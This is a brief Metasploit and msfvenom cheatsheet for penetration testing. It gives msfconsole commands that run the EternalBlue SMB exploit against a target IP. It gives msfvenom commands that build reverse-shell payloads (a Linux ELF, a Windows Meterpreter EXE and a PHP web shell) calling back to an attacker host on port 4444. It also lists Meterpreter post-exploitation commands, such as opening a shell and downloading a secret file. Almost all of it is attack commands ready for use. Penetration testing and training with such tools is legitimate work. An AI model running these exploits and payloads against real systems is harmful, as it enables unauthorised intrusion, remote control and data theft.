# Metasploit & `msfvenom` Cheatsheet

> **Category:** Tools & Cheatsheets  
> **Use Case:** Vulnerability exploitation, payload generation, and post-exploitation

---

## 1. `msfconsole` Basics

```bash
msfconsole -q                           # Start Metasploit quietly
```

```msf
search eternalblue                      # Search modules by keyword/CVE
use exploit/windows/smb/ms17_010_eternalblue
info                                    # Show module details & targets
show options                            # View required parameters
set RHOSTS 192.168.1.10                 # Target IP
set LHOST 192.168.1.5                   # Attacker IP
set LPORT 4444                          # Listener port
check                                   # Check if target is vulnerable (if supported)
exploit                                 # Launch module (or: run)
sessions -l                             # List active sessions
sessions -i 1                           # Interact with session 1
```

---

## 2. `msfvenom` Payload Generation

```bash
# Linux ELF reverse shell
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f elf -o shell.elf

# Windows EXE reverse shell
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f exe -o shell.exe

# PHP web shell
msfvenom -p php/meterpreter_reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f raw -o shell.php
```

---

## 3. Meterpreter Quick Commands

```msf
sysinfo                                 # OS & architecture
getuid                                  # Current user
ps                                      # Running processes
shell                                   # Drop into OS shell
upload /local/file C:\\temp\\file       # Upload file
download C:\\users\\user\\secret.txt .  # Download file
```
